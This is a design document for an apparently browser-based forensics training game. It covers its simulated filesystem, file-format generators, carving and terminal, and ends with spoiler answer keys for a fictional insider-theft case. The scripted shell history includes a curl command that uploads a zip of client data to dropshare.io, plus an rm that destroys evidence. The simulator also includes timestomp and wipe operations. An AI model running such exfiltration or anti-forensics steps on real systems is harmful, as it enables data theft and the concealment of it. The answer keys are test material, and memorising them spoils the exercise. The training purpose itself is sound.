| `access` | `path`, `t` | Sets A only (used in the insider case to show `clients_q3.csv` was read at 22:59:30) |
| `delete` | `path`, `t` | Removes the directory entry (parent's M and C become `t`), clears the file's bitmap bits, sets `flags = F_DEL` (clearing `F_ALLOC`), sets C to `t`. Inode, name, parent pointer, block pointers and data all survive |
| `wipe` | `path`, `t` | Same unlink, then zeroes all 128 bytes of the inode. The inode slot becomes `mode 0` (invisible to `inodes()` and `fls`); the data blocks are free but untouched, so only carving finds them. Inode numbers are never reused, which leaves a visible gap (inode 22 in Locked Ledger, 15 in Backdated) |
| `stomp` | `path`, `t`, `set: { m?, a?, b? }` | Anti-forensics: overwrites the named $SI times only. It does not touch C, `fnB` or `fnM` |

There is no `rename` and no directory deletion op; none of the cases need them.

### Content writes and slack (`setContent`)

- `need = ceil(data.length / 512)`; more than 22 blocks throws `'CarveFS: file too large'`.
- If the inode already has blocks (a rewrite), it keeps the first `need` of them, frees any extra, and allocates only the shortfall.
- Only `data.length` bytes are written, so the tail of the last block keeps whatever was there before. That is real **slack space**, and it matters in Locked Ledger: the overwriting `syslog.1` is 848 bytes, so bytes 336 to 511 of block 22 still hold the old `auth.log` text.
- Then `size`, `nb` and the pointer array (zeroed first) are written.

### Allocation policies (`alloc(n, reuse)`)

Both policies look for **n contiguous free blocks** in the data area and never wrap a run past block 511 (`s + n > NBLOCKS` is skipped).

- **Next-fit (default):** start searching at `cursor`, the block after the last allocation, wrapping around to block 18 only if needed. Because the cursor keeps moving forward, new files land on never-used blocks and deleted data survives intact. It also keeps each file contiguous, which is what lets the carver work.
- **First-fit (`reuse: true`):** start searching at block 18. The first free run of the right size is usually a freed one, so the new file lands on a deleted file's blocks. This is how partial overwrites happen. Note that `alloc` also moves `cursor` after a first-fit write.
- Full disk throws `'CarveFS: disk full'`; more than 63 inodes throws `'CarveFS: out of inodes'`.

### How the reader parses (`Disk`)

| Method | Behaviour |
|---|---|
| `inode(n)` | Decodes the 128-byte record at `1024 + 128n` |
| `inodes()` | Every slot 1 to 63 whose mode is not 0: allocated **and** deleted-but-intact inodes |
| `blockAllocated(b)` / `unallocated()` | Bitmap bit; list of free data blocks |
| `blockOwner(b)` | The **allocated** inode whose pointers include `b`, or 0 |
| `block(b)` | A 512-byte view of block `b` |
| `read(n)` | Follows the inode's block pointers and copies `size` bytes. Works for deleted inodes, which is exactly what `icat` does |
| `overwritten(n)` | For a deleted inode: each of its blocks that is allocated again, with the new owner. Empty for allocated inodes |
| `readDir(n)` | Parses the directory entries in `read(n)` |
| `resolve(path)` | Walks live directory entries from the root; returns 0 if any component is missing. Deleted files never resolve |
| `path(n)` | Rebuilds a path by following `parent` pointers and stored names up to the root (at most 32 levels). If an ancestor has no name it returns `$OrphanFiles/...`, the Sleuth Kit convention |

The builder uses the reader on the image it is building (`new Disk(img)` wraps the same array), so `resolve`, `readDir` and `blockAllocated` during building are the very functions the trainee later runs.

### How deleted paths are rebuilt

A deleted file has no directory entry, so nothing can `resolve` to it. But its inode still holds its `name` and its `parent` inode number, and the parent directory itself is still live. `fls` therefore lists, for each live directory it visits, the live entries from `readDir` followed by every inode with `deleted && parent === dir`, and `Disk.path()` reconstructs `/home/dreyes/.bash_history` from the chain 19 → 3 → 2 → 1. This is the same idea as NTFS's $FILE_NAME attribute carrying the parent reference and name, which is why the field is labelled "name ($FN)" in `istat`.

### What each case image looks like ("Inside the image")

Data blocks only (0 to 17 are metadata in every image). "Deleted, intact" means unallocated in the bitmap but still pointed to by a deleted inode; "residue" means unallocated with no inode at all.

**insider.img (NWA-WS-0142):** 18 `/home`, 19 `/`, 20 `/home/dreyes`, 21 to 24 `Documents`, `Downloads`, `Pictures`, `.config`, 25 `/tmp`, 26 `.X0-lock` (hidden), 27 `user-dirs.dirs`, 28 `.bashrc`, 29 `clients_q3.csv`, 30 `pricing_2025.csv`, 31 `meeting_notes.txt`, **32 `grocery.txt` (deleted, intact)**, 33 to 36 `offsite_2024.jpg`, **37 to 38 `Crestline_Offer.pdf` (deleted)**, 39 to 41 `resignation_letter.docx`, **42 old `.bash_history` (deleted)**, **43 to 44 `q3_clients.zip` (deleted)**, **45 to 52 `Screenshot_...jpg` (deleted)**, 53 new `.bash_history`, 54 to 511 empty. `blkls`: 472 unallocated blocks, 14 holding data.

**ransomware.img (FIN-APP-02):** 18 `/var`, 19 `/`, 20 `/var/log`, **21 to 22 `syslog.1` (reallocated: these were `auth.log`'s first two blocks)**, **23 to 24 `auth.log` (deleted, surviving tail)**, 25 `/var/www`, 26 `/var/www/html`, 27 `/srv`, 28 `/srv/finance`, 29 `/home`, 30 `/home/deploy`, 31 `/tmp`, 32 `.profile`, 33 `index.html`, **34 `old_index.html` (deleted)**, **35 `dpkg.log.1` (deleted)**, **36 `vendors.csv` (deleted)**, **37 `payroll_2025.csv` (deleted)**, 38 `.~lock.vendors.csv#` (hidden), 39 `/tmp/.cache`, **40 to 41 `upd.sh` (deleted)**, **42 `manifest.txt` (deleted)**, **43 to 44 `f.zip` (inode wiped: unallocated residue)**, 45 `payroll_2025.csv.lck`, 46 `vendors.csv.lck`, 47 `README_RESTORE.txt`, 48 to 55 `READ_ME.jpg`, 56 to 511 empty. `blkls`: 467 unallocated, 11 with data.

**fraud.img (HFA-LT-0388):** 18 `/home`, 19 `/`, 20 `/home/kvance`, 21 `Documents`, 22 `Invoices`, 23 `Downloads`, 24 `Pictures`, 25 `bin`, 26 `.profile`, 27 to 30 `invoice_HS-2198.docx`, **31 to 32 `budget_draft.pdf` (deleted)**, 33 to 37 `IMG_2290.jpg`, 38 `ts.py`, **39 old `.bash_history` (deleted)**, **40 to 41 `audit_notice.pdf` (inode wiped: residue)**, 42 to 44 `invoice_HS-2231.docx` (timestomped), **45 to 49 `IMG_2291.jpg` (deleted)**, 50 to 56 `receipt.jpg` (JPEG plus appended zip), 57 new `.bash_history`, 58 to 511 empty. `blkls`: 464 unallocated, 10 with data.

The root directory sits at block 19 and the first directory at 18 because the first `mkdir` allocates the new directory's block before rewriting the root's.


---

## 8. File formats

All evidence bytes are genuine formats, generated from scratch in `src/fs/formats.ts` (no libraries), and parsed back by the same file for `exif`, `unzip`, the viewer and the timestamp candidates.

### ZIP (stored, CRC32, DOS local times)

`zip(files)` writes, for each `{ name, data, mtime }`:

- A 30-byte **local file header**: signature `0x04034b50` (`PK\x03\x04`) at 0, version needed 20 at 4, flags 0, method 0 (**stored**, no compression), DOS time at 10, DOS date at 12, CRC-32 at 14, compressed and uncompressed sizes (equal) at 18 and 22, name length at 26, extra length 0 at 28; then the name, then the raw data.
- A 46-byte **central directory header**: signature `0x02014b50`, version made by 20 and needed 20, time at 12, date at 14, CRC at 16, sizes at 20 and 24, name length at 28, local header offset at 42; then the name.
- A 22-byte **end of central directory** record (EOCD): signature `0x06054b50`, entry counts at 8 and 10, central directory size at 12, central directory offset at 16, comment length 0 at 20.

**DOS time and date** (`dos()`): `time = (h << 11) | (mi << 5) | (s >> 1)` and `date = ((y - 1980) << 9) | (mo << 5) | day`. Two consequences trainees must know:

1. **No timezone.** The value is whatever wall clock the zipping machine had. `unzip -l` ends with "Zip times are local wall-clock time with no timezone." and candidates are labelled `zip entry <name> (local time)`.
2. **2-second resolution.** Seconds are stored halved. In Backdated, `bank_details.txt` was given `20:12:25` but reads back as `20:12:24`.

**Reading:** `unzipList(b)` scans backwards from `length - 22` for the EOCD signature, reads the entry count (offset 10) and the central directory offset (16), then walks central headers while their signature matches, decoding name, size, CRC, DOS time and local header offset. `unzipRead(b, name)` jumps to the local header and skips `30 + nameLen + extraLen`. Offsets are taken relative to the start of the buffer, which is why `unzip -l` on a whole `receipt.jpg` (zip appended at offset 2935) prints the header with no entries; carve the zip out first.

**What the zip entry times mean in each case:** an entry's time is the **source file's** modification time when it was zipped, not when the zip was made. In The Resignation the entries say 2025-02-20 and 2025-01-08 even though the zip was made on 13 March. In Locked Ledger the server clock is UTC, so the `manifest.txt` entry (`02:17:10`) is a usable UTC time. In Backdated the laptop is on London time, so entries read 20:12 BST for a 19:12 UTC event.

### JPEG + EXIF (TIFF IFDs, GPS)

`jpegWithExif(base64Jpeg, exif)` takes a stripped fixture JPEG and splices an **APP1** segment immediately after the SOI marker (`FF D8`): `FF E1`, a 2-byte big-endian length, the identifier `Exif\0\0`, then a little-endian TIFF block (`49 49 2A 00 08 00 00 00`, "II", 42, IFD0 at offset 8).

IFDs are written by `writeIfd`: a u16 entry count, 12-byte entries sorted by tag (tag, type, count, value or offset), a zero next-IFD pointer, then out-of-line values longer than 4 bytes (padded to even length). Types used: 2 ASCII, 3 SHORT, 4 LONG, 5 RATIONAL.

| IFD | Tag | Name (as `exif` prints it) | Source |
|---|---|---|---|
| IFD0 | `0x010f` | Make | `exif.make` |
| IFD0 | `0x0110` | Model | `exif.model` |
| IFD0 | `0x0131` | Software | optional |
| IFD0 | `0x0132` | ModifyDate | set to the same value as DateTimeOriginal |
| IFD0 | `0x8769` | (pointer to Exif IFD) | computed offset |
| IFD0 | `0x8825` | (pointer to GPS IFD) | only when GPS is present |
| Exif | `0x9003` | DateTimeOriginal | `'YYYY:MM:DD HH:MM:SS'`, camera **local** time, no zone |
| Exif | `0x9011` | OffsetTimeOriginal | optional, e.g. `+01:00` |
| GPS | 1 / 2 | GPSLatitudeRef / GPSLatitude | N or S; degrees, minutes, seconds as rationals (`[d,1] [m,1] [s*100,100]`) |
| GPS | 3 / 4 | GPSLongitudeRef / GPSLongitude | E or W |
| GPS | 7 | GPSTimeStamp | three rationals, **UTC** |
| GPS | `0x1d` | GPSDateStamp | `'YYYY:MM:DD'`, UTC |

**Reading:** `readExif(b)` checks `FF D8`, walks markers until SOS (`FF DA`), finds an APP1 whose payload starts `Exif\0\0` and parses the TIFF block in either byte order (II or MM), following the `0x8769` and `0x8825` pointers. It then appends two derived rows: `GPSPosition` (decimal, 5 places, signed by the refs) and `GPSDateTime (UTC)` (date stamp plus time stamp).

**Which time means what:**

| Field | Meaning | Trap |
|---|---|---|
| DateTimeOriginal | When the camera says the shot was taken, in the camera's **local** wall-clock time | Has no zone. In Backdated it says `19:48:10` with OffsetTimeOriginal `+01:00` (BST), so the UTC time is `18:48:10` |
| OffsetTimeOriginal | The local offset, when the camera records one | Optional; the candidates label includes it when present, e.g. `EXIF DateTimeOriginal (camera local +01:00)` |
| GPSDateStamp + GPSTimeStamp | Satellite time of the fix, **always UTC** | The trustworthy one. Offered as `EXIF GPSDateTime (UTC)` |
| ModifyDate (IFD0 DateTime) | Last edit time per the camera or editor | Same value as DateTimeOriginal here; not used for scoring |

**How the candidates parse EXIF times:** `evidence.ts` turns `'2025:04:02 19:48:10'` into `2025-04-02T19:48:10Z`, i.e. it reads the wall clock **as if it were UTC**. That is deliberate: the dropdown shows the raw value and the trainee must realise it is an hour off. A test pins that the DateTimeOriginal candidate for the Backdated photo is exactly 3,600 s after the GPS one.

### DOCX (zip + core.xml)

`docx(lines, meta, zipTime)` builds a stored zip with three parts, all stamped with the same `zipTime` (local wall clock):

1. `[Content_Types].xml`: default XML type and an override for `/word/document.xml`.
2. `docProps/core.xml`: `dc:title`, `dc:creator`, `cp:lastModifiedBy`, `cp:revision`, `dcterms:created`, `dcterms:modified` (ISO with `Z`, so UTC), XML-escaped.
3. `word/document.xml`: one `<w:p><w:r><w:t>` paragraph per line.

It omits the `_rels/.rels` relationships part that Office writes, so treat it as a forensic specimen with genuine OOXML parts rather than a document Word will open.

`readDocx(b)` reads `core.xml` with a regex over `<dc:|cp:|dcterms:name>value<` and joins every `<w:t>` of `document.xml` with newlines. `exif <file>` falls back to it when there is no JPEG EXIF, printing a "docProps/core.xml" table and the "Document text". `sniff()` reports a zip containing `word/document.xml` as "Microsoft Word 2007+".

**Which time means what:** `dcterms:created` is when the document was first created **according to the application** (it travels inside the file and survives copying); `dcterms:modified` is the last save. Neither is changed by a filesystem timestomp, which is why in Backdated `core.xml` still says `2025-04-02T18:04:30Z` while the forged $SI times say January. A third clock is the zip entry time of the parts, which is local time (19:20:00 BST for the forged invoice, matching `modified` 18:20:00Z).

### PDF

`pdf(lines)` writes a minimal valid PDF 1.4: header `%PDF-1.4`, five objects (Catalog, Pages, one A4 Page with `MediaBox [0 0 595 842]`, a content stream, a Courier Type1 font), a cross-reference table with the **real byte offsets** of each object, a trailer, `startxref` and `%%EOF\n`. The content stream is `BT /F1 11 Tf 40 780 Td 14 TL (line) ' (line) ' ... ET` (the `'` operator moves to the next line and shows text), with `(`, `)` and `\` escaped. Because the text is uncompressed, `strings` shows it directly, e.g. `(Sent: 2025-04-02 17:38 UTC)`.

### `sniff()` (what `file` prints)

| Test | Result |
|---|---|
| empty | `empty` |
| `FF D8 FF` | `JPEG image data`, plus `, Exif standard` if `readExif` finds EXIF |
| `%PDF-` | `PDF document, version 1.4` (bytes 5 to 7) |
| u32 `0x04034b50` at 0 | `Microsoft Word 2007+` if it contains `word/document.xml`, else `Zip archive data, v2.0 to extract, stored` |
| `#!` | `script, ASCII text executable` |
| first 512 bytes are all tab, LF, CR, 32 to 126 or ≥ `0xC2` | `ASCII text` |
| otherwise | `data` (e.g. the `.lck` ciphertext) |

`cat` refuses anything whose sniff result does not match `ASCII`, `script` or `empty`, and suggests `strings`, `hexdump`, `exif` or `unzip -l`.

### The timezone traps, in one table

| Clock | Zone | Where it appears |
|---|---|---|
| Inode $SI and $FN times | UTC (Unix seconds) | `istat`, all three cases |
| Shell history `#epoch` lines | UTC (Unix seconds) | old `.bash_history` in The Resignation and Backdated (`HISTTIMEFORMAT` is set in `.bashrc` / `.profile`); `date -d @<epoch>` converts |
| EXIF DateTimeOriginal | camera local | Backdated photo (+01:00); Resignation screenshot (no offset, UTC wall clock) |
| EXIF GPS date and time | UTC | Backdated photos |
| DOCX `core.xml` | UTC (ISO `Z`) | resignation letter, both invoices |
| ZIP entry times | local wall clock, 2 s resolution | every zip and docx; Backdated's `.profile` sets `TZ=Europe/London` |
| Text inside files | whatever the author wrote | `auth.log` lines (syslog format, no year, server in UTC); PDF "Sent: ... 17:38 UTC" |

London in April 2025 is BST, UTC+1, which the Backdated objectives spell out.

---

## 9. Carving

`src/fs/carve.ts` implements foremost/PhotoRec-style signature carving: find a header, read forward to the format's footer.

### `extent(b, p)`: the one routine both carvers share

Given a buffer and a position that might be a header, it looks at a window of at most `MAX = 64 * 1024` bytes and returns `{ offset, type, bytes }` or `null`:

| Type | Header | Footer and length rule |
|---|---|---|
| `jpg` | `FF D8 FF` | first `FF D9` (EOI) at or after offset 2; length = EOI position + 2 |
| `pdf` | `%PDF-` | first `%%EOF`; length = position + 5, plus 1 if the next byte is `\n` |
| `zip` / `docx` | `PK 03 04` | first EOCD `PK 05 06`; length = EOCD + 22 + its comment length (u16 at EOCD + 20). Typed `docx` if the carved bytes contain `word/document.xml` |

### `carveUnallocated(disk)`

1. Takes the sorted list of unallocated data blocks (`disk.unallocated()`).
2. At the **start of each free block** (headers are only checked at block boundaries, like sector-aligned carvers) runs `extent` against the whole image.
3. Keeps a hit unless it starts inside a previous hit, so a multi-block file is reported once.

The terminal names hits `/recovered/carved_<block, 4 digits>.<type>` (e.g. `carved_0043.zip`) with source "carved from block 43", and reminds the trainee: "Carved files have no filename or timestamps; only their content survives."

What it finds today:

| Case | Hits |
|---|---|
| The Resignation | PDF block 37 (853 B, the deleted offer letter), ZIP block 43 (858 B, the deleted `q3_clients.zip`), JPG block 45 (4,089 B, the deleted screenshot). All three are deleted-but-intact files, so their carved bytes are identical to `icat`'s and hash the same |
| Locked Ledger | ZIP block 43 (708 B): `f.zip`, whose inode was wiped. The only way to get it |
| Backdated | PDF block 31 (643 B, the `budget_draft.pdf` decoy), PDF block 40 (835 B, `audit_notice.pdf`, inode wiped), JPG block 45 (2,114 B, deleted `IMG_2291.jpg`) |

### `carveEmbedded(bytes)`

Finds files hidden **inside** one file. It first skips the host's own structure: it computes `extent(b, 0)` and starts scanning after it (so a JPEG's own bytes, or a docx's internal zip entries, are not reported as hidden). From there it checks **every byte** for a ZIP, PDF (`%PDF`) or JPEG header, runs `extent` on each, records hits and jumps past them.

`carve /home/kvance/Pictures/receipt.jpg` prints "Found ZIP at offset 2935 (0xb77), 463 bytes → /recovered/receipt.jpg.embedded_0.zip". The receipt JPEG's EOI is at 2933 to 2934, the appended zip runs from 2935 to 3397, and the file is 3,398 bytes, which is why hint 5 says "receipt.jpg is bigger than a 200x140 image should be". Image viewers stop at FFD9 and never show the zip. `hexdump -s 2928 -n 32` on the file shows `ff d9 50 4b 03 04` side by side.

### Assumptions and limits (be ready to say these)

- **Contiguity.** Both carvers read forward from the header in one run. CarveFS's allocator always allocates contiguous runs, so this holds in Carve; on a real fragmented disk, a carved file can be truncated or include another file's bytes.
- **Block alignment** for unallocated carving: a header that does not start a block is ignored (embedded carving checks every byte instead).
- **First footer wins.** A JPEG is cut at the first `FF D9` (true in these fixtures; a thumbnail or binary EXIF data containing `FF D9` would cut it early). A PDF is cut at the first `%%EOF`, so an incrementally updated PDF would be truncated.
- **64 KiB window.** Nothing larger can be carved (CarveFS files are at most 11,264 B anyway).
- **Three formats only:** JPEG, PDF, ZIP (and DOCX as a ZIP subtype). No PNG, GIF, Office binary formats or text carving (text files such as the old `auth.log` have no signature; you recover those by `icat`).
- **The window may run into allocated blocks.** `extent` reads the raw image, so if the footer lay beyond a reallocated block, the carve would include the new owner's bytes. Nothing in the current cases does this.
- **Carved files have no metadata.** No name and no inode, so their only timestamps are the ones inside the content (zip entry times, PDF text).

---

## 10. The terminal

Source: `src/term/commands.ts` (`run`, `complete`, `HELP`) and `src/ui/Terminal.tsx` (input handling). The shell is not a real shell: it is a dispatcher over `Disk`, so there is nothing to escape into.

### Parsing and conventions

- A line is split by `/"[^"]*"|'[^']*'|\S+/g` and surrounding quotes are stripped, so `grep "renewal" file` works. There are **no pipes, redirects, globs, variables or command chaining**; a `|` is just another argument.
- File arguments go through `target()`: a path under `/recovered/` reads the in-memory recovered overlay; anything else is resolved through live directory entries relative to the cwd (`absPath` handles `.` and `..`). Directories are refused with "Is a directory". A purely numeric argument that does not resolve gets a hint: "(for inode numbers use icat/istat)".
- Errors thrown inside a command are caught and printed in red, prefixed once with the command name, e.g. `cat: missing file operand`.
- Unknown commands print `<cmd>: command not found. Type help`.
- Output uses ANSI colours (`C.dim`, `red`, `green`, `amber`, `blue`, `cyan`, `bold`).

### Every command

| Command | Flags and arguments | Behaviour and edge cases |
|---|---|---|
| `help` | | Prints the `HELP` table plus "Tab completes, ↑/↓ history. Recovered files live in /recovered." |
| `ls` | `-a`, `-l` (also `-la`, `-al`), optional dir | Lists **live** directory entries only. Hidden means a name starting with `.` or the inode hidden flag; shown only with `-a`. Directories in blue with a trailing `/`. `-l` prints `drw-r--r--` / `-rw-r--r--`, inode, size and M time to the minute (UTC). At `/` a pseudo-entry `recovered/` is appended (inode shown as `-`). `ls /recovered` lists recovered files (`-l` adds size and the source, e.g. "← icat inode 19 (/home/dreyes/.bash_history)"); empty prints "(empty: use icat or carve to recover files here)". A file argument prints its path; `ls /recovered/<file>` shows that recovered file. Bundled flags expand before any command sees them (`-lah` is `-l -a -h`, `fls -rd` is `fls -r -d`), and `-A` is treated like `-a` |
| `cd` | dir (default `/`) | Changes cwd; `/recovered` is allowed even though it is not in the image; a file or missing path prints "cd: X: No such directory" |
| `pwd` | | Prints the cwd |
| `cat` | file | Prints text (UTF-8 decoded, trailing newline dropped). Binary files are refused with the detected type and the tools to use instead |
| `file` | file | `<arg>: <sniff result>` |
| `fls` | `-r` recurse, `-d` deleted only, optional dir (default cwd) | For each directory: live entries in directory order, then deleted inodes whose parent is that directory. Format `r/r` or `d/d`, a red `*` for deleted, the inode number, `(realloc)` if any of a deleted file's blocks now belong to another file, then the path. Recurses into live directories only. If any deleted entry is printed it calls `onFlsDeleted`, which switches the explorer's "show deleted" on. Unknown dir: "fls: X: not found"; a regular file: "fls: X: Not a directory"; nothing to show: "(no entries)" |
| `istat` | inode (1 to 63) | Prints allocation state (Allocated / Not Allocated (deleted)), `[hidden flag]`, name ($FN), parent inode and reconstructed path, type and size; the four $SI times (B, M, A, C) with "← set when the file was deleted" on C for deleted inodes; the two $FN times (B, M); a red **TIMESTOMP INDICATOR** when `btime < fnBtime` or `mtime < fnBtime`; the direct blocks; and one "⚠ block N now belongs to inode M: content there has been OVERWRITTEN" line per reallocated block. Non-numbers, 0 and 64+ print "expected an inode number (see fls)"; a free slot prints "inode N is unused" |
| `icat` | inode, optional name | Copies the inode's bytes into `/recovered/<name>`; default name `<ino>_<name>` (or `<ino>_orphan`). Prints the byte count, the SHA-256, a partial-recovery warning ("⚠ 2 of 4 blocks were reallocated: this is a partial recovery.") and "Next: file / cat / strings ..., then tag it." A directory inode is refused with a pointer to `fls -r -d /`. The optional name is a file inside `/recovered`: `offer.pdf`, `./offer.pdf` and `/recovered/offer.pdf` all save `offer.pdf`; a path elsewhere or a name with a `/` is refused. Re-using a name overwrites silently |
| `blkls` | | "Image: 512 blocks × 512 B    data area starts at block 18", the unallocated count, how many still hold non-zero data, the list of those blocks, and "Inspect one with: hexdump -b <block>" |
| `carve` | (none) | Carves unallocated space (section 9); each hit goes to `/recovered/carved_NNNN.<type>` |
| `carve <file>` | file (live or recovered) | Carves inside a file; hits go to `/recovered/<basename>.embedded_<i>.<type>` with source "embedded in <path> @ offset N"; nothing found prints "No embedded file signatures found." |
| `hexdump` | `-s <offset>`, `-n <len>` (default 512), file; or `-b <block>` | Classic 16-byte rows with offset, hex and an ASCII gutter. `-b` dumps a raw image block (labelled allocated or UNALLOCATED, offsets are absolute image offsets), range-checked ("hexdump: -b takes a block number from 0 to 511"; fractions are refused too). `-s` must be a whole number from 0 and `-n` from 1, otherwise a usage line is printed instead of NaN offsets. If more bytes remain: "... N more bytes (use -n <bytes> or -s <offset>)" |
| `strings` | `-n <min>` (default 4), file | Runs of printable ASCII (32 to 126) at least `min` long; a non-numeric or zero `-n` prints a usage line |
| `grep` | text, file | Case-insensitive substring match per line, matches highlighted in red; needs both arguments ("usage: grep <text> <file>"); no regex |
| `exif` | file | JPEG EXIF tag by tag (section 8), else DOCX `core.xml` plus document text, else "No EXIF or Office metadata found." |
| `unzip` | `-l <zip>` (or just `<zip>`); `-p <zip> <entry>` | `-l` prints Length, Date, Time, Name plus the local-time warning; not a zip: "unzip: not a zip archive (no end-of-central-directory record)". `-p` prints one entry ("unzip: entry X not found"), and without an entry name prints usage. A zip appended to another file (its end record's offsets point into the host file) is reported as "not a zip archive" rather than as an empty listing; `carve <file>` extracts it |
| `sha256sum` | file | `<hash>  <arg>` |
| `date` | `-d @<epoch>` | UTC, e.g. "Thu, 13 Mar 2025 23:03:10 UTC"; "date: invalid epoch" (also for a bare `@`, which used to print 1970); anything else prints "usage: date -d @<epoch>" |
| `tag` | file (live or recovered) | Hashes the bytes and calls `onTag`: the Workspace adds an evidence card with timestamp candidates. Same SHA twice: "Already on the evidence board (same SHA-256)." Prints "Tagged <path>", the hash and "Placed on the evidence timeline. Drag it into order and pick its true timestamp." |
| `open` | file | Shows the file in the viewer panel; prints nothing |
| `clear` | | Returns `ESC[2J ESC[H` |
| `whoami` | | `examiner` |

### /recovered naming

| Source | Name | Source label shown on the card |
|---|---|---|
| `icat 19` | `19_.bash_history` | `icat inode 19 (/home/dreyes/.bash_history)` |
| `icat 4 mine.log` (or `./mine.log`, `/recovered/mine.log`) | `mine.log` | `icat inode 4 (/var/log/auth.log)` |
| `carve` | `carved_0043.zip` | `carved from block 43` |
| `carve <file>` | `receipt.jpg.embedded_0.zip` | `embedded in /home/kvance/Pictures/receipt.jpg @ offset 2935` |

Recovered files keep the inode number for `icat` results (so their card offers inode timestamps); carved files have none. `/recovered` lives only in memory: it is not saved and is empty after a reload.

### Tab completion (`complete`)

- **First word:** command names derived from the `HELP` rows by stripping `<placeholders>`, `[optional parts]` and `|`, keeping bare lowercase words, plus `help`: `ls cd pwd cat file fls istat icat blkls carve hexdump strings grep exif unzip sha256sum date tag open clear whoami help`.
- **Later words:** paths relative to the cwd from **live** directory entries (directories get a trailing `/`), recovered names under `/recovered/`, and `recovered/` at the root. Deleted files and inode numbers are not completed.
- One match completes the word and adds a space (no space after a directory); several matches complete the common prefix and print the options dimmed; no match leaves the line alone.

### Line editing, history, copy and paste (`Terminal.tsx`)

- Enter runs the line (the typed line is echoed once; it used to be printed twice); Backspace deletes; ↑/↓ walk a 500-entry history; Ctrl+C clears the line (prints `^C`) unless text is selected; Ctrl+L clears the screen; Tab completes. Non-printable characters are stripped and a line is capped at 4,096 characters (a dim `…` shows truncation).
- **Copy:** select, then Ctrl+Shift+C, or Ctrl+C while a selection exists, or right-click on a selection (the custom key handler stops Ctrl+Shift+C opening the browser inspector). **Paste:** Ctrl+V (the browser's native paste event).
- **Multi-line paste runs each line in order.** Pasted text is split on line breaks; complete lines are queued, the last partial line stays in the input buffer.
- **One queue, one pump.** Every command, typed, pasted or injected by the GUI, goes through a single queue drained in order, so a click that lands mid-command waits its turn instead of interleaving. While a command runs, single keystrokes are ignored.
- **GUI injection.** `Workspace` calls `exec(cmd)`, which bumps an `inject` prop; the terminal draws the prompt and the command as if typed, then runs it. This is how "the GUI always teaches the CLI equivalent".
- **Focus.** A global mousedown listener returns focus to the terminal unless the click is on a field or a control. The keydown listener only pulls focus for a single printable character with no modifier (and never for Space on a control), so Tab and Shift+Tab move through the page normally and Ctrl+C copies selected page text.
- The prompt is `examiner@carve:<cwd>$`. On open, a banner shows the case title, volume label, "CarveFS", the size in KiB, and tips ("Start with fls -r -d / ...", the copy and paste keys).


---

## 11. The cases (SPOILERS)

> **SPOILER WARNING.** This section contains the full answer keys, the hint text, the decoys and step-by-step solutions for all three cases. In the product these live only on the server (`src/cases/*.ts`). Inode numbers, block numbers, sizes and hashes below were produced by running the real code on the real images.

Common to all cases: 5 evidence items and 3 decoys. Any other file is **neutral**: tagging it changes nothing, because precision only counts SHA-256s that appear in the key (see section 12). Evidence is matched by SHA-256 of the recovered bytes, so the recovery method does not matter, but the bytes do: tagging the wrong copy (for example the live, rewritten `.bash_history` instead of the deleted original) earns nothing.

### Case 1: The Resignation (Easy)

**Metadata:** id `insider`, volume label `NWA-WS-0142`, skills "Listing deleted entries, Inode recovery, Shell-history epochs".

**Story (brief).** Daniel Reyes, a senior account manager at Northwind Analytics, resigned on 14 March 2025 and joined competitor Crestline Partners. Two weeks later Crestline began approaching Northwind clients using exact renewal dates and floor pricing. You have an image of his workstation home directory; HR says he "cleaned up his laptop" before returning it. **Objectives:** recover deleted files that show what was taken, how, and why; build a timeline of his last two days with accurate UTC timestamps.

**What really happened:** he received an offer whose signing bonus depends on "bringing a book of business", drafted his resignation, zipped the client list and pricing, uploaded the zip to dropshare.io with curl, screenshotted the "Upload complete" page, deleted the evidence and his shell history, and started a fresh, innocent-looking history.

**Scripted operations (UTC, in script order):**

| Time | Op | Path | Notes |
|---|---|---|---|
| 2024-11-04 08:00 to 08:01 | mkdir | `/home`, `/home/dreyes`, `Documents`, `Downloads`, `Pictures`, `.config`, `/tmp` | |
| 2025-03-13 08:55:02 | write (hidden) | `/tmp/.X0-lock` | X server lock file. **Decoy** |
| 2024-11-04 08:01 | write | `.config/user-dirs.dirs`, `.bashrc` | `.bashrc` sets `HISTTIMEFORMAT="%F %T "`, which is why history has epoch lines |
| 2025-02-20 10:12 | write | `Documents/clients_q3.csv` | 5 clients with renewal dates |
| 2025-01-08 15:40 | write | `Documents/pricing_2025.csv` | list and floor prices |
| 2025-03-03 14:05 | write | `Documents/meeting_notes.txt` | |
| 2025-03-08 11:20 | write | `Documents/grocery.txt` | **Decoy** (deleted later) |
| 2024-12-02 16:30 | write | `Pictures/offsite_2024.jpg` | EXIF Google Pixel 8, DateTimeOriginal 2024:11:29 12:14:03 +00:00. **Decoy** |
| 2025-03-12 18:30 | write | `Downloads/Crestline_Offer.pdf` | **Evidence: offer** |
| 2025-03-13 09:15 | write | `Documents/resignation_letter.docx` | core.xml created 09:15:00Z, modified 09:31:00Z, revision 2; zip time 09:31:00. **Evidence: resign** |
| 2025-03-13 22:59:30 | access | `Documents/clients_q3.csv` | A time shows the client list was read |
| 2025-03-13 23:02:15 | write | `.bash_history` | first 6 lines of the old history (inode 19 is born here) |
| 2025-03-13 23:02:15 | write | `/tmp/q3_clients.zip` | entries `clients_q3.csv` (2025-02-20 10:12:00) and `pricing_2025.csv` (2025-01-08 15:40:00). **Evidence: zip** |
| 2025-03-13 23:04:40 | write | `Pictures/Screenshot_2025-03-13_23-04-40.jpg` | EXIF GNOME / gnome-screenshot 41.0, DateTimeOriginal 2025:03:13 23:04:40, no offset. **Evidence: shot** |
| 2025-03-13 23:08:05 | write (`as: 'old-history'`) | `.bash_history` | the full 408-byte history rewrites inode 19 in place. **Evidence: history** |
| 2025-03-13 23:07:50 | delete | the zip, the screenshot, the offer PDF | |
| 2025-03-13 23:07:51 | delete | `grocery.txt` | |
| 2025-03-13 23:08:05 | delete | `.bash_history` (inode 19) | |
| 2025-03-13 23:09:12 | write | `.bash_history` (new inode 22) | `#23:09:00 ls`, `#23:09:05 libreoffice Documents/resignation_letter.docx` |

**The deleted history (inode 19), as recovered:**

```text
ls
cd Documents
#1741906721                     2025-03-13 22:58:41 UTC
ls -la
#1741906935                     23:02:15
zip /tmp/q3_clients.zip clients_q3.csv pricing_2025.csv
#1741906990                     23:03:10
curl -s -F "file=@/tmp/q3_clients.zip" https://dropshare.io/api/upload
#1741907078                     23:04:38
gnome-screenshot -f ~/Pictures/Screenshot_2025-03-13_23-04-40.jpg
#1741907270                     23:07:50
rm /tmp/q3_clients.zip ~/Pictures/Screenshot_2025-03-13_23-04-40.jpg ~/Downloads/Crestline_Offer.pdf
#1741907285                     23:08:05
